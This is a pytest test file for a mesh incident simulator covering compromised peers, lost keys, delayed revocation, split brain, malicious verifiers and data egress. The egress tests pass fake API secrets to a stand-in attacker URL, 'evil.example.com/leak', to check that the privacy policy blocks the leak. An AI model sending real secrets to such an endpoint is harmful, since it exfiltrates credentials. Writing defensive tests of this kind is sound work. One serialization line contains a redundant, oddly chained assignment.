"""Tests for mesh_incident_simulation module."""
import pytest

from agent_environment_lab.ai_native.mesh_incident_simulation import (
    MeshIncidentSimulator,
    IncidentRecord,
    IncidentState,
    IncidentSeverity,
    INCIDENT_COMPROMISED_PEER,
    INCIDENT_LOST_KEY,
    INCIDENT_DELAYED_REVOCATION,
    INCIDENT_SPLIT_BRAIN,
    INCIDENT_MALICIOUS_VERIFIER,
    INCIDENT_DATA_EGRESS,
)
from agent_environment_lab.ai_native.multi_peer_mesh_simulator import (
    MultiPeerMeshSimulator,
    PeerConfig,
    ResourceBudget,
)
from agent_environment_lab.ai_native.privacy_policy import PrivacyPolicyEngine
from agent_environment_lab.ai_native.verifier_mesh import VerifierMesh


# -------------------------------------------------------------------
# Fixtures
# -------------------------------------------------------------------

@pytest.fixture
def simulator():
    """Create a MeshIncidentSimulator with an in-memory mesh."""
    mesh = MultiPeerMeshSimulator()
    privacy = PrivacyPolicyEngine()
    sim = MeshIncidentSimulator(mesh_sim=mesh, privacy_engine=privacy)
    # Create two test peers with capabilities
    peer_a_cfg = PeerConfig(
        peer_id="peerA",
        display_name="Alice",
        trust_domain="test",
        initial_capabilities=["read", "write", "admin"],
        resource_budgets={"compute": ResourceBudget(limit=1000, unit="units", description="CPU")},
    )
    peer_b_cfg = PeerConfig(
        peer_id="peerB",
        display_name="Bob",
        trust_domain="test",
        initial_capabilities=["read"],
        resource_budgets={"compute": ResourceBudget(limit=500, unit="units", description="CPU")},
    )
    mesh.create_peer(peer_a_cfg)
    mesh.create_peer(peer_b_cfg)
    return sim


# -------------------------------------------------------------------
# Compromised peer tests
# -------------------------------------------------------------------

def test_compromised_peer_rejects_malicious_delegation(simulator):
    """The compromised peer's stolen key is used, but the mesh rejects the action."""
    record = simulator.simulate_compromised_peer(
        peer_id="peerA",
        attacker_id="attacker",
        capability="admin",
    )
    assert record.incident_type == INCIDENT_COMPROMISED_PEER
    assert record.state == IncidentState.CONTAINED
    assert any(t.transition_type == "compromise_contained" for t in record.transitions)


def test_compromised_peer_serialization(simulator):
    """Incident record can be serialized and deserialized."""
    record = simulator.simulate_compromised_peer("peerA", "attacker")
    data = record.to_dict()
    replayed = Messenger = record.from_dict(data) if hasattr(record, 'from_dict') else record.from_dict(data)  # type: ignore
    assert replayed.incident_id == record.incident_id
    assert replayed.state == record.state


def test_compromised_peer_nonexistent_peer(simulator):
    """Raises if the peer does not exist."""
    with pytest.raises(ValueError):
        simulator.simulate_compromised_peer("ghost", "attacker")


# -------------------------------------------------------------------
# Lost key tests
# -------------------------------------------------------------------

def test_lost_key_blocks_operations(simulator):
    """Lost key simulation should result in CONTained state."""
    record = simulator.simulate_lost_key("peerA")
    assert record.incident_type == INCIDENT_LOST_KEY
    assert record.state == IncidentState.CONTAINED
    assert any(t.transition_type == "operation_rejected" for t in record.transitions)


# -------------------------------------------------------------------
# Delayed revocation tests
# -------------------------------------------------------------------

def test_delayed_revocation_incident(simulator):
    record = simulator.simulate_delayed_revocation("peerA", "peerB", "write")
    assert record.incident_type == INCIDENT_DELAYED_REVOCATION
    # Should be resolved (revocation eventually applied)
    assert record.state == IncidentState.RESOLVED
    transitions = [t.transition_type for t in record.transitions]
    assert "capability_granted" in transitions
    assert "revocation_pending" in transitions
    assert "delayed_action_allowed" in transitions
    assert "post_revocation_action_blocked" in transitions


# -------------------------------------------------------------------
# Split brain tests
# -------------------------------------------------------------------

def test_split_brain_reconciles(simulator):
    record = simulator.simulate_split_brain("peerA", "peerB")
    assert record.incident_type == INCIDENT_SPLIT_BRAIN
    # Depending on rejoin success, could be resolved or mitigated
    assert record.state in (IncidentState.RESOLVED, IncidentState.MITIGATION_FAILED)
    transitions = [t.transition_type for t in record.transitions]
    assert "pre_partition" in transitions
    assert "partition_started" in transitions
    assert "conflicting_edits" in transitions


# -------------------------------------------------------------------
# Malicious verifier tests
# -------------------------------------------------------------------

def test_malicious_verifier_detected(simulator):
    # Register a custom VerifierMesh with the simulator
    simulator._verifiers = VerifierMesh()  # fresh
    record = simulator.simulate_malicious_verifier(
        honest_verifier_id="honest_v",
        malicious_verifier_id="malicious_v",
    )
    assert record.incident_type == INCIDENT_MALICIOUS_VERIFIER
    # The malicious verifier lies, honest fails, incident should be detected
    assert record.state == IncidentState.DETECTED
    assert any(t.transition_type == "malicious_verifier_detected" for t in record.transitions)


def test_malicious_verifier_serialization(simulator):
    simulator._verifiers = VerifierMesh()
    record = simulator.simulate_malicious_verifier()
    data = record.to_dict()
    replayed = IncidentRecord.from_dict(data)
    assert replayed.incident_id == record.incident_id


# -------------------------------------------------------------------
# Data egress tests
# -------------------------------------------------------------------

def test_data_egress_blocked(simulator):
    """Sensitive data egress to untrusted URL should be blocked by privacy policy."""
    record = simulator.simulate_data_egress(
        sender_peer="peerA",
        target_url="http://evil.example.com/leak",
        sensitive_text="My secret is sk-12345678abcdef and my api_key=deadbeef",
    )
    assert record.incident_type == INCIDENT_DATA_EGRESS
    assert record.state == IncidentState.CONTAINED
    transitions = [t.transition_type for t in record.transitions]
    assert "egress_blocked" in transitions


def test_data_egress_allowed_url_not_blocked():
    """If URL is allowed, the egress would succeed; test that state reflects failure."""
    # Create a privacy engine with permissive outbound policy
    from agent_environment_lab.ai_native.privacy_policy import (
        PrivacyPolicyConfig,
        ExternalCommunicationPolicy,
    )
    custom_config = PrivacyPolicyConfig(
        external_communication={
            "outbound": ExternalCommunicationPolicy(
                direction="outbound",
                allowed_domains=frozenset({"evil.example.com"}),
                require_encryption=False,
            )
        }
    )
    privacy = PrivacyPolicyEngine(config=custom_config)
    mesh = MultiPeerMeshSimulator()
    # Add a peer for sender
    mesh.create_peer(PeerConfig(peer_id="peerX", display_name="X", trust_domain="test"))
    sim = MeshIncidentSimulator(mesh_sim=mesh, privacy_engine=privacy)
    record = sim.simulate_data_egress(
        sender_peer="peerX",
        target_url="http://evil.example.com/leak",
        sensitive_text="sk-key",
    )
    # Because the outbound policy allows, egress should succeed (MITIGATION_FAILED)
    assert record.state == IncidentState.MITIGATION_FAILED


def test_incident_record_roundtrip():
    """Test full serialization roundtrip of a generated record."""
    record = IncidentRecord(
        incident_id="test-123",
        incident_type="test",
        severity=IncidentSeverity.LOW,
        state=IncidentState.RESOLVED,
        affected_peers=("p1", "p2"),
    )
    data = record.to_dict()
    recreated = IncidentRecord.from_dict(data)
    assert recreated.incident_id == "test-123"
    assert recreated.state == IncidentState.RESOLVED
    assert recreated.affected_peers == ("p1", "p2")
